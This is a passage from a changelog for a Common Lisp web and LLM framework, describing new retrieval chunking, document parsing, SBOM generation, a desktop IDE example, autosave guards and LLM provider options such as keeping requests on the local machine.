  - The mbedTLS library must be rebuilt (`sbcl --script scripts/build-mbedtls.lisp --force`),
    because the C in `aion/src/tls/c/ouranos_tls.c` gained functions and `aion/tls:+shim-version+`
    is now 4. The loader refuses a library built from the old file.

- **`praxeon/retrieval` has `structure-chunker`, which cuts a section at its Markdown headings
  and then into chunks that fit a token budget, counted in the embedding model's own tokens**
  (#1457). A section within `:budget` tokens (default 512) stays one `:whole-section` chunk.
  A longer one is split at its `#` to `######` heading lines, outside fenced code, and each
  heading's text is packed into runs of whole paragraphs (`:whole-paragraph`); a paragraph over
  the budget is cut into windows of `:budget` tokens overlapping by `:overlap` (default 64),
  claiming `:window`. A chunk's sub-locator is its heading path, for example
  `"Scope > Exclusions, part 2"`. Tokens come from a `model-tokenizer` through `token-starts`;
  `make-llama-server-tokenizer` asks llama-server's `POST /tokenize` for them, and signals
  `tokenizer-mismatch` when the pieces it returns do not spell the text. The chunker's id,
  `structure/1:<tokenizer id>:<budget>:<overlap>`, changes with any setting, so a corpus is
  re-chunked on its next sync. Offsets a tokenizer returns that are not offsets into the text
  signal `bad-token-starts`. Each chunk's text is tokenized again on its own, because a
  tokenizer can count part of a text differently from the whole, and a chunk over the budget
  that way is cut again into `:window` chunks; a single character that needs more tokens than
  the budget signals an error.

- **`praxeon/retrieval` has a document parser protocol, `parse-document`, and the new opt-in
  system `praxeon/tika` implements it with Apache Tika server** (#1457). `parse-document` takes
  a file's bytes, or a pathname, with optional `:content-type` and `:name`, and returns a
  `parsed-document` whose `parsed-document-text` has each heading as a Markdown heading line,
  which `structure-chunker` splits at, and whose `parsed-document-metadata` is a hash table of
  the parser's fields. `make-tika-parser` sends one `PUT /rmeta/html` per document and reads
  the text and the metadata from that one reply; embedded documents, such as an email's
  attachments, are left out. Code in `<pre>` becomes a fenced block, so a `#` line in it is not
  a heading, and a line of ordinary text that would read as a heading or a fence gets a
  backslash in front. Each table row is one paragraph, with its cells separated by `" | "`. The text is read from `X-TIKA:content` or, from Tika 4, `tk:content`; a
  reply with neither signals `deliberation-failure`. A refusal from Tika signals
  `provider-request-failed`, and so does a 200 reply that records a container exception
  (`X-TIKA:EXCEPTION:container_exception` or `tk:exception:container-exception`), as Tika's
  reply for an encrypted document does.

- **`evaluate-retrieval` reports `:section-recall`, `:mrr` and `:ndcg` beside `:hits` and
  `:recall`, `load-eval-questions` reads a labelled set from a JSON Lines file, and each passage
  records the step that ranked it in `passage-stage`** (#1460). The new figures are the means
  over the questions of recall@k, reciprocal rank and nDCG@k, from the new Coalton module
  `praxeon/retrieval/metrics` (`recall-at`, `reciprocal-rank`, `ndcg-at`, `mean`); a section
  counts once however many of its chunks came back. `make-eval-question` takes `:relevant`, a
  list of `(document-id . section-id)`, for a question that more than one section answers, and
  `eval-question-answers` returns a question's sections either way. A bad line in the file
  signals `invalid-eval-question` with its line number. `passage-stage` is `:vector`,
  `:keyword`, `:fused` or `:reranked`, and NIL from `retrieve-exact` and `retrieve-whole`. The
  existing keys of `evaluate-retrieval`'s plists are unchanged. The user guide describes how to
  measure answer quality with RAGAS offline, with its telemetry off.

- **`praxeon/docs/fips.md` states the FIPS 140-3 boundary for the offline service** (#1463).
  TLS terminates at a FIPS-mode proxy or ingress in front of the service, and the service
  listens on plain HTTP inside the cluster; `aion/tls` is not on the FIPS path. The document
  lists each use of Ironclad in the service and whether it is security-relevant. Signed grants
  (`make-ed25519-verifier`, `decode-grant-token`) are not used in a FIPS deployment, because
  Ed25519 is not an approved algorithm of the RHEL 9 OpenSSL FIPS provider (CMVP certificate
  #5573). `aion/random` is to get a `RAND_bytes` backend for session ids, stream tickets, CSRF
  tokens and quoting nonces. Database authentication is an open requirement, because
  `cl-postgres` computes SCRAM-SHA-256 with Ironclad. Two safeguards are planned and not yet
  in the service: a check at startup that OpenSSL selects the FIPS provider (#1484), which a
  deployment does for now by calling `aion/evp:fips-enabled-p`, and a refusal of outbound calls
  at runtime (#1459), which a deployment's egress rules provide for now.

- **`cons sbom SYSTEM [--output FILE]` writes a CycloneDX 1.5 bill of materials for an ASDF
  system, and `cons/sbom:sbom` returns it from Lisp** (#1461).
  - Syft, which Iron Bank's pipeline runs, does not read ASDF systems or Quicklisp. This lists the
    Lisp dependencies it misses.
  - Each primary system the named system depends on becomes a component, with its `:version`
    or Quicklisp release, its `:license`, its source and a SHA-256.
  - A component from Quicklisp carries the dist's archive URL, archive MD5 and content SHA-1. A
    component from another tree carries a SHA-256 over its `.asd` and component files, and that
    tree's git remote and commit when it has them.
  - SBCL contribs are `sbcl-contrib` components.
  - The `:models` argument adds `machine-learning-model` components.
  - The document has no timestamp, so the same graph gives the same bytes.
  - The system `cons/sbom` needs `com.inuoe.jzon` and `ironclad`. Core `cons` does not load it.


- **A macOS desktop app can be both compressed and signed: `ouranos-dump:dump-core` takes
  `:compression`, and `scripts/build-desktop-app.lisp` takes `--compress`** (#1428). Before,
  only `dump-executable` took `:compression`, and an executable with its core inside cannot be
  signed on macOS. `--compress` dumps a zstd-compressed core on every OS. On macOS the core stays
  `sbcl.core`, separate from the launcher and the runtime, so `scripts/build-dmg.sh` signs the
  .app as before. Both dump functions now refuse `:compression` on an SBCL built without core
  compression, before anything is dumped, and `--compress` is refused at the start of the build;
  `ouranos-dump:compression-supported-p` answers the question. `scripts/build-sbcl.sh` builds an
  SBCL that has it.
- **`aion/cdp:browser-exited` names the browser's process id** (#1305). The new reader
  `browser-exited-pid` returns it, and the message now reads "The browser (process N) was killed by
  signal 9 before it was ready." or "The browser (process N) exited with code 1 before it was
  ready." The id lets the message be matched to an entry about that process in the system's log;
  on macOS the kernel logs the processes it kills for memory or for an invalid code signature. An
  app that matched the old message should match "was killed by signal" or "exited", which are
  unchanged, rather than "The browser was" or "The browser exited".
- **`hyperion/router:router` leaves out a NIL entry, so a route that exists only sometimes is
  written in its place in the table** (#101). `(router (route :get "/" #'home) (when dev (route
  :get "/api/dev-error" #'dev-error)) (route :get "/x/:id" #'x))` no longer needs
  `(apply #'router ...)` with the conditional routes gathered into a list at the end. The other
  entries keep their order, so first match still wins. An entry that is neither NIL, a route nor
  a mount still signals `route-error`.
- **`aion/fs:reparse-kind` says which kind of link or Windows reparse point a path is: `:symlink`,
  `:junction`, `:cloud`, `:other`, or `nil` for a plain file or directory** (#1164).
  `aion/fs:file-attributes` reports `:reparse-point` and `aion/fs:link-p` is true for every
  reparse point, so an app that refused links also refused a folder synced by OneDrive, whose
  files-on-demand placeholders are reparse points with a cloud tag. An app can now refuse
  `:symlink` and `:junction` and accept `:cloud`. `aion/fs:reparse-tag` gives the tag itself,
  read from `FindFirstFileW` without opening the file, so asking does not make OneDrive download
  it. `aion/fs:reparse-tag-kind` classifies a tag: `IO_REPARSE_TAG_CLOUD` and `_CLOUD_1` to
  `_CLOUD_F` are `:cloud`. On Linux and macOS a symbolic link is `:symlink` and anything else
  `nil`. Both signal `aion/fs:reparse-kind-error` when the path cannot be read, for example
  because it does not exist. A root, `/` or a drive root such as `C:\` or `\\?\C:\`, is asked about as
  the root itself. `link-p` and `delete-tree` are unchanged and still treat every
  reparse point, a cloud placeholder included, as a link. `:cloud` is tested only through `reparse-tag-kind` on
  the tags Windows defines, not on a real placeholder; `:symlink` and `:junction` are tested on
  real links.

- **hyperion/unsaved: an unsaved-changes guard for forms that autosave** (#982). A page that
  writes `hyperion/unsaved:unsaved-changes-guard` holds a link click, a form submit, or an htmx
  request that would replace the form, while a save made with
  `hyperion/unsaved:autosave-attributes` is waiting, in flight or failed. The guard sends a
  waiting save at once and continues the navigation when the save succeeds. When a save fails, or
  has not been answered after `:hold-timeout` seconds (10 by default), a bar asks the user to
  "Leave without saving" or "Stay". Closing the tab or reloading gets the browser's own
  beforeunload dialog.
  - Each autosaving form carries `data-hyperion-save-state`: `clean`, `pending`, `saving` or
    `failed`. The guard draws no indicator; an app styles one from this attribute.
  - Back and forward are not held. The guard sends a waiting save, and if a save that was in
    flight fails after the page changed, it adds the notice `:guard/lost` to
    `hyperion/notice:notice-region`. The region must be outside the page's `hx-history-elt`
    for that notice to be seen. Going back drops a navigation the guard was holding. Going
    forward again marks a form restored from htmx's history cache `clean` or `failed` from the
    outcome of its last save. The guard writes `data-hyperion-save-key` and
    `data-hyperion-save-edits` on an autosaving form for this, so an outcome applies only to the
    form that sent the save, and the restored form is `clean` only when the save carried every
    edit it holds; a form the user types in after going forward keeps its newer change pending.
  - A failed save is shown by the notice region; for an aborted save, and where the region's
    script would not show it (`data-hyperion-notices="off"` or `:htmx-errors nil`), the guard
    adds its own notice. A save whose response replaces its own form (`hx-swap="outerHTML"`)
    counts as answered.
  - The text keys are `:guard/unsaved`, `:guard/failed`, `:guard/lost`, `:guard/leave` and
    `:guard/stay`. `guard-script` gives the script for an app under a Content-Security-Policy
    that serves it itself (`:script nil`), and `:nonce` is taken as in `notice-region`.
  - Documented in `hyperion/docs/user-guide.md`, "Autosave and unsaved changes".

- **praxeon/image: `gpt-image-2.6-sunburst` and `gpt-image-2.6-flare` have rows in
  `praxeon/image:*openai-image-prices*`** (part of #1374). A request to either model now gets an
  estimated `:cost` on `:image-usage`, and `praxeon/image:openai-image-cost` prices it; before,
  neither model was in the table, so both gave no cost. The rates are text input $5, image input
  $8 and image output $30 per million tokens, read from OpenAI's pricing page on 2026-11-29.
  `upstream.sexp` records that date in "OpenAI image prices: gpt-image-2.6-sunburst" and "OpenAI
  image prices: gpt-image-2.6-flare". The default model, `praxeon/image:*openai-image-model*`,
  is still `gpt-image-2.5-flare`.

- **hyperion/server-uv: the response head is written straight into octets, allocating less than
  half as much per request** (part of #1238). `hyperion/http1:head-parts-flat` returns a head as
  the strings that make it up (`head-parts-ok?`, `head-parts-list`, `head-parts-reason`). server-uv
  copies them once into the octet vector it writes, where the head was built by nested string
  concatenation and then encoded again. `encode-head-flat` returns the same `String` as before,
  joined from the same parts, so the two cannot disagree, and the checks and refusals are
  unchanged. Header names given as keywords are capitalised once per name, not once per response.
  Measured on an 8-CPU Linux host against the commit before: 5.7 KB allocated per `/ping` request
  instead of 14.0 KB, and CPU per request down 6 to 12%.

- **praxeon/llm: `ollama-model-location` tells whether an Ollama model runs on this machine**
  (#1171). A local Ollama server also serves cloud models through the same API, so a loopback base
  URL does not mean a model runs locally. `(ollama-model-location provider &optional model)`
  returns `:local`, `:remote` or `:unknown`, the remote host or NIL, and a reason. Unknown is never
  reported as local.
  - `:local` only when the server is Ollama v0.12.0 or later, `/api/show` and `/api/tags` report no
    `remote_host` and `/api/tags` lists the model, and the base URL is on this machine.
  - `:remote` carries the host, such as `https://ollama.com:443`. A model whose name ends in
    `-cloud` is also `:remote`, with the host NIL, as an answer from the name and not the server.
  - The answer is about the moment it was asked: a model can be pulled again, as a cloud
    reference, under the same name.

  The fields come from Ollama's source (v0.12.0 added them); no server was measured.

- **`aion/sexp:read-data` can read keywords from outside without creating new ones, or with a
  limit on how many it creates** (#1166). With `:intern-keywords t`, every keyword in the input
  was interned before the caller could look at it, and an interned keyword is never freed, so a
  server reading user input could grow its memory without bound. `:intern-keywords :existing`
  reads a keyword that already exists as the keyword, and a new one as an
  `aion/sexp:unknown-keyword`, whose `unknown-keyword-name` is the name upper-cased (`:foo` reads
  as one named `"FOO"`). It interns nothing, and it is neither a string nor a symbol, so the
  caller can tell it from the string `"FOO"` and decides what to accept. `write-data` refuses it
  as `:unwritable`.
  Under `:intern-keywords t`, the new `:max-new-keywords` argument (default
  `aion/sexp:*max-new-keywords*`, `nil`, meaning no limit) is the most keywords one call
  creates: the next new keyword is refused with `unsafe-data` reason `:too-many-new-keywords`
  before it is interned. `:intern-keywords` now accepts only `nil`, `t` and `:existing`, where
  any true value used to mean `t`. A keyword argument `read-data` or `write-data` does not accept
  (`:intern-keywords`, `:max-new-keywords`, `:comments`, `:symbols`) now signals the new
  `aion/sexp:argument-error`, with `argument-error-argument` and `argument-error-value`, instead
  of a plain `simple-error`.
- **praxeon/web: the chat can run as a JSON service with no page** (#1338, part of #67).
  `praxeon/web:make-app`, `start` and `serve-forever` take `:surface`: `:ui` (the default, the
  page as before), `:service` or `:both`. Under `:service` and `:both` the app serves
  `POST /api/conversations`, `POST /api/conversations/:id/messages`, which starts a turn and
  answers 202 with a cursor, and `GET /api/conversations/:id/events`, which answers the items
  after `?after=N` as JSON, or without it streams them as Server-Sent Events under
  `:transport :sse`. Under `:service` there is no page, poll, asset route or embed panel;
  `POST /api/message` and `POST /api/cancel` remain on every surface, and grants work the same
  way, with the `Session` header or a stream ticket. `:surface :service` with `:embed-origins`
  is an error. `serve-forever` reads `--service` and `--server` from the command line unless
  given `:surface`; `praxeon/web:surface-from-arguments` is the function it uses. An app that
  passes neither flag keeps `:ui`. An app whose own command line already uses `--service` or
  `--server` for something else should pass `:surface` to `serve-forever` explicitly, or the flag
  changes what it serves.

- **praxeon/web: an app can draw the chat's bubbles itself** (#1340, part of #67).
  `praxeon/web:make-app`, `start` and `serve-forever` take `:render-item`, a function of the
  agent's name and a copy of a transcript item (a plist with `:kind` `:user`, `:assistant` or
  `:turn-ended`, `:turn`, and `:text`, or `:outcome` and `:message`). It returns the item's HTML
  as a string, or `nil` for the default bubble. The page, the poll and the event stream all use
  it. Its output goes into the page as it is, so a renderer that writes a message's text into its
  own HTML escapes it; `:trusted-replies` applies only to the default bubbles. With no
  `:render-item`, the items are the same bytes as before.

- **praxeon/chat-ui: `composer` takes the options a host needs to use it as its own message
  form** (#1335). `:label` shows a visible `<label>` tied to the box, `#msg`; `:placeholder`
  (`nil` for none), `:autofocus` (true unless `:disabled`) and `:maxlength` set the box;
  `:hidden-fields`, a list of `(name . value)` strings, are sent as hidden inputs with each
  message, and the name `"message"` is refused; `:hx-target`, `:hx-swap` (`"none"` by default)
  and `:hx-include` set the form's htmx attributes. With none of them, the form is the one it
  rendered before.

- **praxeon/web: the chat page shows the agent's reply while the model writes it, and a Stop
  button ends the turn** (#1339). While a model call streams, each page update carries the text
  so far in the agent's bubble, as a `#px-draft` element at the end of `#chat`; the finished reply
  replaces it. `praxeon/web:make-app`, `start` and `serve-forever` take `:stream-text`: `:auto`,
  the default, shows the draft only when the app gives no `:responder`, because a responder such
  as a guardrail or a translator can change the reply after the model wrote it; `t` shows it for
  any responder, and `nil` never. The new route `POST /api/cancel` stops the turn that is running
  through `praxeon/actor:*turn-cancel*`, which closes the provider's connection; the turn ends
  with a `:turn-ended` item whose outcome is `:cancelled`, the page shows "Stopped." and no reply
  is published. A JSON client gets `{"cancelled": true}` or `false`. With grants, the route needs
  the same session as `POST /api/message`. `praxeon/chat-ui:composer` takes `:cancel-action`,
  which adds the button, and `praxeon/chat-ui:stop-button` is exported; the embed panel's script
  enables the button with the composer. An app that renders its own page and wants the button
  passes `:cancel-action "/api/cancel"` to `composer`.

- **`scripts/setup.sh` can provision SBCL without downloading it** (part of #1216), for a machine
  where SourceForge refuses SBCL downloads.
  - `--sbcl-tarball=FILE` installs SBCL from a binary tarball you already have. setup checks FILE
    against `SBCL_SHA256_X86_64_LINUX` in `scripts/versions.env` before unpacking it. On a
    mismatch it stops, prints both checksums and leaves the file where it is. This path makes no
    request to SourceForge. It is for Linux x86-64, the only Linux binary with a pinned checksum.
  - `--use-installed-sbcl` never downloads or installs SBCL. setup uses the installed one only
    when its `--version` is exactly `SBCL_VERSION`, and otherwise stops with the pinned and the
    found version; with `--check`, a different version is reported as missing.

  Without either option setup behaves as before. `scripts/setup.ps1` has the same options as
  `-SbclMsi` and `-UseInstalledSbcl` (entry above).

- **`cons outdated` reports whether an app is current, and every new app records the Ouranos
  release it was made from in `ouranos.pin`** (#716). Run from an app's directory, `cons outdated`
  prints three sections:
  - **framework:** the release in `ouranos.pin` against the newest `v*` release, the CHANGELOG's
    "An app may have to act" entries in between, and whether the framework checkout is at the
    pinned commit;
  - **toolchain:** the running SBCL, the Coalton that loads and the Quicklisp dist, each against
    the framework's `scripts/versions.env` and `coalton.pin`;
  - **app pins:** the app's own `upstream.sexp`, checked as Ouranos checks its own.

  It is offline unless given `--online`, which asks the framework's remote for its newest
  release and each `upstream.sexp` entry's upstream for its latest version. It exits 0 whatever it
  finds; with `--strict` it exits 1 on any gap, for an app's CI.

  `ouranos.pin` has two fields, in the style of the tree's other `.pin` files:
  ```
  release v0.1.7
  commit  9e2915f1…
  ```
  `release` is the newest `v*` tag at or before the framework commit the app was made from, and
  `commit` is that commit in full. `cons init` writes it. `cons conform` writes it into an existing
  app that has none, and never overwrites one, not even with `--force`. An app without the file
  still works: `cons outdated` reports its release as unknown and says to run `cons conform`.
  **An existing app can add the file with `cons conform`.** New apps also get an `upstream.sexp`
  that lists nothing yet, with its format described in its header.

- **`hyperion/desktop-ui`: a desktop of floating windows served as one page, as a proof of
  concept** (#1218). A new aux system; hyperion's core does not load it. It depends on
  `aion/dynamic`. `make-desktop` and `open-window` build a desktop of `window` objects, each with
  a render function, named actions and its own data; `make-app` serves it, with routes under
  `/window/:id`; the page moves, resizes, raises and closes windows by posting events to
  `POST /window/:id/event`, which answers 204 for a close and an open. The window's state and the
  events are Coalton types in `hyperion/desktop-ui/state`, changed only by `apply-event`.
  `inspect-window`, `inspect-event` and `inspect-desktop` return property lists, and
  `open-inspector` adds a window that shows them. A window names its render function by symbol,
  so redefining the function changes the window's next render, and `render-window-body` shows a
  `serious-condition` signalled by a render function in the window. Nothing is saved between
  runs. This is experimental and its names may change.

  The page learns of every change over `GET /events`, a Server-Sent Events stream over one
  `hyperion/feed` per desktop, written through `hyperion/sse`, which the page opens once with
  `EventSource`; it does not poll. `open-window`, `remove-window`, `dispatch-event` and
  `window-changed` publish on the feed, so a window opened from a REPL with `open-window` appears
  on a connected page without a reload, and `window-changed` sends the window's body, its
  position and the record of any inspector looking at it. Each event carries the HTML, rendered
  when the event is written, and `event-data` documents the event format. A window's `:refresh`
  interval, which may be a fraction of a second, is served by a timer thread on the server,
  named `desktop-ui timer: TITLE`, which runs only while a page is connected. `stop-desktop`
  ends the streams and the timer, and an app calls it when its server stops;
  `desktop-subscribers` counts the open streams. `GET /events` stays open, so the server must
  run each request on its own thread or on a pool.

  When an event replaces a window's body, the page keeps every element that has an id and
  `data-ou-preserve`: the old node is put back in place of the new element with the same id, so
  its value stays, and when the focus was on it, or on an element inside it such as a code
  editor's editable element, the focus comes back with the same selection. Text being typed
  into an input is therefore not lost when a job's output pushes the window's body.
  `*page-scripts*` is a list of script URLs, empty by default; `render-page` adds a deferred
  `<script src>` for each, after htmx, in order. An app binds it around a request, as it binds
  `*css*`, and serves the scripts itself.
- **`hyperion/desktop-ui/jobs`: background jobs for a desktop's windows, with cancel, a time
  limit and captured output** (#1218). A new package in the `hyperion/desktop-ui` system.
  `start-job` runs a function on a thread of its own and returns at once. In that thread
  `*standard-output*` appends to the job's output, and `hyperion/desktop-ui:window-changed` is
  called for the job's window when it writes (at most once every `*change-interval*` seconds) and
  when it ends. `cancel-job` records `:cancelled` and interrupts the thread; `:time-limit`
  records `:timed-out`; a function that signals any `serious-condition`, including running out
  of stack, ends as `:failed`. `:bindings` passes special bindings such as `*package*` into the
  thread, and `:on-stop` with `:stop-grace` stops work the function gave to another thread.
  `job-status`, `job-output`, `job-result`, `job-error-text`, `wait-job`, `inspect-job`,
  `find-job`, `window-jobs`, `desktop-jobs` and `all-jobs` read jobs; `*output-limit*` and
  `*job-history*` bound what is kept. The status is the Coalton type `Job-Status` in
  `hyperion/desktop-ui/job-status`, changed only by `next-status`. Under `sbcl --script` or
  `--lose-on-corruption`, SBCL ends the process when a thread runs out of stack, and neither
  handler runs.
- **`praxeon/examples/ouranos-ide`: an example IDE on `hyperion/desktop-ui`, with a REPL, an
  agent and a code editor evaluated by Coalton's `mine/runtime`** (#1218). `build-desktop`
  builds a desktop of seven windows: `repl`, `clock`, `chart`, `agent`, an inspector looking at
  the clock, `editor`, and `files` (#1228, in the next entry), so `inspect-desktop` lists seven
  windows. `start` serves it on
  127.0.0.1 and `native-window` shows it in a native window; `stop` calls `stop-desktop`, ends
  the event streams before it stops the server, so each stream finishes as a complete response,
  deletes the chart's database file, and then calls the new `stop-editor`.

  REPL input and agent turns run as background jobs. `repl-eval` and `agent-say` answer at once
  with a running entry that has a Cancel button. The REPL and agent windows each have an action
  `cancel` (`repl-cancel`, `agent-cancel`), which cancels the job whose id is in the form field
  `cancel`; the Cancel button posts to it, and `repl-eval` and `agent-say` do not read that
  field. REPL input, Coalton or Lisp, has the time limit `*eval-time-limit*` (20 seconds), and an
  agent's turn has `*turn-time-limit*` (300). A second input to a REPL window whose last input is
  still running is refused, and so is a second turn for an agent whose last turn is still
  running. `repl-entry` is a class, and `inspect-repl-entry` and `inspect-agent-turn` describe an
  entry, with `:number`, `:output`, `:job` and the kinds `:running`, `:cancelled` and
  `:timed-out`. A window's transcript is kept newest first and cut to `*transcript-limit*`
  (200). Element ids start with the window's own (`win-repl-transcript`, `win-agent-chat`), so
  two REPL windows do not write into each other, and the input fields carry an id and
  `data-ou-preserve`.

  The `editor` window (`render-editor`, with the actions `eval` and `cancel`: `editor-eval`,
  `editor-cancel`) holds a CodeMirror 6 editor with Lisp highlighting and bracket matching, from
  the committed bundle `praxeon/examples/ouranos-ide/editor/ouranos-editor.min.js`, which
  `make-app` serves at `+editor-url+` (`/ide/editor/ouranos-editor.min.js`) and adds to the page
  through `*page-scripts*`. Running the IDE needs no Node; `editor/build.sh` rebuilds the bundle
  with npm and esbuild. The Evaluate button, or Mod-Enter, sends the selection, or the whole
  buffer, to a child SBCL running `mine/runtime`, through the runtime client in
  `praxeon/examples/ouranos-ide/runtime`, as a job with a Cancel button and the time limit
  `*editor-time-limit*` (60 seconds, plus `*runtime-start-limit*`, 300, while the first
  evaluation starts the runtime). In Coalton mode a run of definitions is compiled together and
  other forms are evaluated (`coalton-runs`); Lisp mode evaluates in the child's `CL-USER`. One
  evaluation runs at a time across all editor windows. `inspect-editor-entry` describes an
  evaluation. `stop-runtime` kills the child, and `runtime-ready-p` says whether it runs.
  `stop-editor` cancels a running evaluation and kills the child; when it runs while an
  evaluation is starting the runtime, the start kills the child it made instead of keeping it.
  The runtime client's `runtime-busy-p` says whether a request is waiting for its reply. A
  request that the client stopped waiting for, and that later fails in the child, does not hold
  up the requests after it: the client leaves the debugger it entered.

  The example depends on `hyperion/server-uv`, so loading it needs libuv: run `sbcl --script
  scripts/build-libuv.lisp` once from the root of the tree, or install libuv on the system.
  `start` and `native-window` take a `:server` keyword whose default is
  `hyperion/server:default-server`, so `HYPERION_SERVER` chooses the backend, and a `:workers`
  keyword whose default is `*workers*`, 16. Each open page holds one handler thread for its
  `GET /events` stream, and with hyperion/server's default of 2 for `:uv`, two open pages would
  leave every other request waiting. `start` passes `:log nil` to `hyperion/server:start` and
  wraps the app in `hyperion/logging:wrap` with every path treated as a quiet path, so a
  successful request logs at `:trace` and a failed one is still logged.
- **The Ouranos IDE example opens a project folder, shows its file tree, and edits and saves its
  files in tabs** (#1228), in `praxeon/examples/ouranos-ide`. The `files` window
  (`render-files`, with the action `open-project`: `files-open-project`) opens a folder as the
  project, shows its tree with folders that expand and collapse, and leaves out names
  starting with a dot (`.git`), `node_modules` and compiled Lisp files until "Show hidden" is
  pressed. A file clicked in the tree opens in a tab of the `editor` window, which gains the
  actions `save`, `close`, `switch`, `reload` and `dismiss` (`editor-save`, `editor-close`,
  `editor-switch`, `editor-reload`, `editor-dismiss`); the scratch buffer stays as the first
  tab. Save (the button, or Mod-S) writes a temporary file in the same folder and renames it
  over the file; on Linux and macOS the temporary file first gets the file's permission bits.
  A file keeps its line endings: the editor holds the text with LF, and a CRLF file is written
  back with CRLF. A file that mixes line endings, or has a CR alone, is not opened, and a
  read-only file is not saved (`path-refused`). When the file changed on disk since it was
  opened or last saved, nothing is written and the window asks whether to overwrite it, reload
  it or keep editing. Closing a tab
  with unsaved changes asks first. New file and New folder make entries inside the project. The
  new package `praxeon/examples/ouranos-ide/project` holds the file access: every path is
  relative to the project's folder and is refused (`path-refused`) when it resolves outside it
  through `..` or a symbolic link, checked on the resolved path; on Windows a path through any
  link is refused, because SBCL's `truename` does not follow a junction. The committed editor
  bundle includes the tabs (same npm packages). The system depends on `aion/fs` and, on Unix,
  `sb-posix`.
- **dokimasia: `cons acceptance` runs an app's suite in a headless browser from the command line**
  (#1028). `dokimasia/cons.lisp` is new, with the targets `build`, `test`, `repl` and
  `acceptance`. `cons acceptance SYSTEM=<system> SUITE=<suite>` loads the system, runs the suite and
  exits 0 when every row passed, 1 when a row failed or was not run (a run with no browser exits 1),
  and 2 for a wrong parameter, a system that does not load, or a suite that is not defined.
  `VIEWPORTS` (`desktop`, `phone`) and `SCHEMES` (`light`, `dark`) take comma-separated names, and
  `OUT` is the directory for the report and screenshots, by default `build/dokimasia/`. An app can
  copy the target into its own `cons.lisp` unchanged. The functions behind it are
  `dokimasia:run-from-command-line`, which quits with the code, and
  `dokimasia:command-line-exit-code`, which returns it; `dokimasia:parse-viewports` and
  `dokimasia:parse-schemes` read the lists and signal `dokimasia:command-line-error`. See
  "From the command line" in `dokimasia/README.md`.

- **praxeon/llm: a provider can add vendor-specific fields to its request body, such as OpenAI's
  `"store": false` or OpenRouter's `"provider": {"data_collection": "deny"}`** (#1172).
  `praxeon/llm:anthropic` and `praxeon/llm:openai-compatible` take `:extra-body`, a JSON object as
  a string or an `equal` hash-table, added to every request; when not passed it is read from
  `PRAXEON_<IMPL>_EXTRA_BODY` (or `PRAXEON_<ROLE>_EXTRA_BODY`, or `PRAXEON_LLM_EXTRA_BODY` for the
  shared backend), so `make-provider-from-env` reads it too. Binding `praxeon/llm:*extra-body*`
  adds fields to the calls made inside it, replacing the provider's field of the same name, and a
  thread started through `aion/dynamic:inheriting` carries it. A field the provider builds itself
  (`model`, `messages`, `stream` and the like), or a value that is not a JSON object, signals
  `praxeon/conditions:invalid-extra-body`. A provider whose new
  `praxeon/llm:supports-extra-body-p` is false signals `praxeon/conditions:extra-body-unsupported`
  from `complete` when `*extra-body*` has fields, instead of sending the request without them.
  `praxeon/llm:provider-extra-body` reads a provider's fields. A request with no extra fields is
  unchanged. See "Vendor-specific request fields" in `praxeon/docs/user-guide.md`.

- **praxeon: `make-agent :cache-messages t` marks each request's latest message as the end of the
  cacheable prefix, so a multi-step tool turn reads the earlier steps from the provider's cache**
  (#1317). With `:cache-system t` alone, the cached prefix was the tools and the system prompt, and
  every message, tool results included, was sent at full price on every step. The mark goes on
  what is sent, never on `agent-history`. It is added after the history is trimmed and before the
  retrieved facts, which follow it, so a change to the facts does not change the cached prefix.
  With `offload-tool-results` clearing, the messages before the mark change only when a new batch
  is cleared. A request that already carries four cache marks (Anthropic's limit), counting tool
  specs, the system prompt and messages, gets no further mark. With the option on, a message
  whose content is a string is sent as one text part. Off by default; `agent-cache-messages`
  reads it, and `move-conversation` keeps the new agent's own setting.

  With the option on and a `:history-budget`, the history is trimmed in steps instead of one
  exchange at a time: it is sent from the same first exchange while it fits the budget, and when
  it no longer fits, old exchanges are dropped until it fits half the budget. Trimming one
  exchange at a time near the budget changed the cached prefix on almost every step, and each such
  step wrote the whole history to the cache again at 1.25 times the uncached price. The step after
  a trim, or after a cleared batch, still writes the cache again, and between trims less history
  is sent than the budget allows. A step that adds more than about 20 content blocks, such as 10
  or more parallel tool calls, also misses the cache, because Anthropic looks back about 20 blocks
  for the previous mark. Where the last trim left the history is conversation state, and
  `move-conversation` moves it.

- **dokimasia's "the page did not settle" message says, for each request still in flight, why the
  settle check kept waiting for it** (#1308). It names each request's URL, its type, the frame and
  loader of the document that made it (or `none` when the browser's event carried none), and how
  many milliseconds ago it was sent, followed by the row's latest navigations, newest first, with
  their frame and loader. The settle check stops waiting for a request when a navigation replaces
  the document that made it, so these are the values to compare when a report shows a request it
  did not stop waiting for. The message still begins `the page did not settle within N seconds`,
  and the list of requests now follows a colon instead of `such as`.

- **The image providers `openai-images` and `google-images` take `:stay-local t`** (#1302), as
  the chat and embedding providers do since #1293. `make-openai-images`, `openai-images-from-env`,
  `register-openai-image`, `make-google-images`, `google-images-from-env` and
  `register-google-image` take `:stay-local`; `provider-stay-local` reads it, default NIL. Each
  image request is then sent with `aion/http-client`'s `:stay-local`: it uses no proxy, it is
  refused before connecting when the base URL's host is not loopback, and a redirect off the
  machine is refused. The refusal reaches the caller as `aion/http-client:stay-local-refused`. It
  is not turned into `praxeon/image:image-request-failed`, so the generate-image means does not
  tell the agent to try again later.

- **`hyperion/oauth:forwarding-response` answers a form POST that starts a sign-in with a page
  that forwards the browser** (#1181). It returns a 200 HTML page with a meta refresh to the URL
  and a link to it, with `Cache-Control: no-store` and `Referrer-Policy: no-referrer`, and refuses
  a URL that is not http or https. Use it in place of a 303 to the authorization server when the
  app's Content-Security-Policy has `form-action 'self'`: browsers apply that directive to a
  redirect that follows a form submission and block the 303 without showing anything.
  `aion/docs/oauth.md` and `hyperion/docs/middleware-security.md` describe the problem and the
  other ways round it.

- **A praxeon provider can be set so that every request it sends stays on this machine**
  (#1293). `anthropic`, `openai-compatible` and the remote embedding providers
  (`openai-compatible-embeddings`, `voyage-embeddings`) take `:stay-local t`. The new exported
  generic `provider-stay-local` reads the setting and answers NIL for any provider without it.
  Each request is then sent with `aion/http-client`'s `:stay-local` (#1212): it uses no proxy, it
  is refused before connecting when the endpoint's host is not loopback, and a redirect off the
  machine is refused. The refusal reaches the caller as `aion/http-client:stay-local-refused`,
  not wrapped in `provider-request-failed`, so a retry under `*retry*` or an app's fallback to
  another provider on `provider-request-failed` does not act on it.

- **`aion/http-client` can mark a request as one that must not leave this machine** (#1212).
  `make-request` takes `:stay-local t` (reader `request-stay-local`; the default NIL changes
  nothing). Such a request uses no proxy for http or https, so an https request to 127.0.0.1 no
